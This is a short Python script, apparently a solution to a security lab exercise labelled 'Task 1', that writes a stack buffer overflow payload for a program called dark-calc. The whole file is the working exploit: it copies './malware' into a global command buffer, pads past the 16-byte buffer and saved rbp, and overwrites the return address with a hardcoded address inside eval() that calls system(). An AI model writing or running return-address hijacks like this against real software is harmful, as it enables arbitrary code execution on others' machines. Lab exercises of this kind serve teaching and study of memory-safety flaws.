#!/usr/bin/env python3
"""Task 1: hijack dark-calc's return address to run ./malware.

The leading "./malware\\0" makes input()'s strcpy() place the string
"./malware" into the global command_buf (0x6030d0). We then overwrite
input's return address with the address inside eval() that loads
command_buf into rdi and calls system().
"""
import struct
import sys

payload = b"./malware\x00"                 # -> command_buf via strcpy
payload += b"A" * (0x18 - len(payload))    # fill buffer(16) + saved rbp(8)
payload += struct.pack("<Q", 0x401a6b)     # eval: mov rdi, command_buf; call system

sys.stdout.buffer.write(payload)
